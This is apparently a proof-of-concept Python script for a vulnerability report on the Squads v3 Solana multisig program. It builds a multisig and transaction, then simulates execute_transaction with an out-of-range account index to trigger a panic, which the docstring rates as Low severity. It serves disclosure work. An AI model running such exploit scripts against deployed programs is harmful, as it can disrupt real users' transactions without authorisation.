"""Squads v3 — out-of-range `account_list` index in execute_transaction.

`execute_transaction` does `ctx.remaining_accounts[index]` (direct indexing, no bounds check) while
unrolling `account_list`. An index >= remaining_accounts.len() panics. Reachable only by a member
(self-inflicted), so expected severity is Low — this proves the defect, not a payout.
"""

import base64
import struct
import sys

sys.path.insert(0, ".")

import sqd_alt as A
import sqd_v3 as V
from solders.instruction import AccountMeta, Instruction
from solders.keypair import Keypair
from solders.system_program import ID as SYS_ID

V3 = V.V3


def main():
    creator, member_b, recipient = (Keypair() for _ in range(3))
    create_key = Keypair()
    for kp in (creator, member_b, recipient, create_key):
        A.airdrop(kp)

    ms = V.ms_pda(create_key.pubkey())
    data = (V.D("create") + struct.pack("<H", 1) + bytes(create_key.pubkey())
            + V.bvec(sorted([creator.pubkey(), member_b.pubkey()])) + struct.pack("<I", 0))
    print("create:", A.send(A.tx_of([Instruction(V3, data, [
        AccountMeta(ms, False, True), AccountMeta(creator.pubkey(), True, True),
        AccountMeta(SYS_ID, False, False)])], creator, [creator])))

    vault = V.authority_pda(ms, 1)
    A.send(A.tx_of([Instruction(SYS_ID, V.sol_transfer(5_000_000_000), [
        AccountMeta(creator.pubkey(), True, True), AccountMeta(vault, False, True)])], creator, [creator]))
    print("vault:", vault, "bal", A.balance(vault))

    idx = struct.unpack("<I", base64.b64decode(A.acct(ms)["data"][0])[12:16])[0] + 1
    tx = V.tx_pda(ms, idx)
    print("create_transaction(1):", A.send(A.tx_of([Instruction(
        V3, V.D("create_transaction") + struct.pack("<I", 1), [
            AccountMeta(ms, False, True), AccountMeta(tx, False, True),
            AccountMeta(creator.pubkey(), True, True), AccountMeta(SYS_ID, False, False)])],
        creator, [creator])))

    ipda = V.ix_pda(tx, 1)
    inc = V.incoming(SYS_ID, [V.meta(vault, True, True), V.meta(recipient.pubkey(), False, True)],
                     V.sol_transfer(100_000_000))
    print("add_instruction:", A.send(A.tx_of([Instruction(
        V3, V.D("add_instruction") + inc, [
            AccountMeta(ms, False, False), AccountMeta(tx, False, True),
            AccountMeta(ipda, False, True), AccountMeta(creator.pubkey(), True, True),
            AccountMeta(SYS_ID, False, False)])], creator, [creator])))
    print("activate:", A.send(A.tx_of([Instruction(V3, V.D("activate_transaction"), [
        AccountMeta(ms, False, False), AccountMeta(tx, False, True),
        AccountMeta(creator.pubkey(), True, True)])], creator, [creator])))
    print("approve:", A.send(A.tx_of([Instruction(V3, V.D("approve_transaction"), [
        AccountMeta(ms, False, False), AccountMeta(tx, False, True),
        AccountMeta(creator.pubkey(), True, True)])], creator, [creator])))

    remain = [AccountMeta(ipda, False, False), AccountMeta(SYS_ID, False, False),
              AccountMeta(vault, False, True), AccountMeta(recipient.pubkey(), False, True)]

    def ex(al):
        return Instruction(V3, V.D("execute_transaction") + struct.pack("<I", len(al)) + bytes(al),
                           [AccountMeta(ms, False, True), AccountMeta(tx, False, True),
                            AccountMeta(creator.pubkey(), True, True)] + remain)

    err, logs = A.simulate(A.tx_of([ex([200])], creator, [creator]))
    panics = [l for l in logs if "panic" in l or "SBF" in l]
    print("\nOOB account_list=[200] ->", err, panics[:2])
    e2, l2 = A.simulate(A.tx_of([ex([0, 1, 2, 3])], creator, [creator]))
    print("CONTROL simulate ->", e2)
    for l in l2[-8:]:
        print("   ", l)


if __name__ == "__main__":
    main()
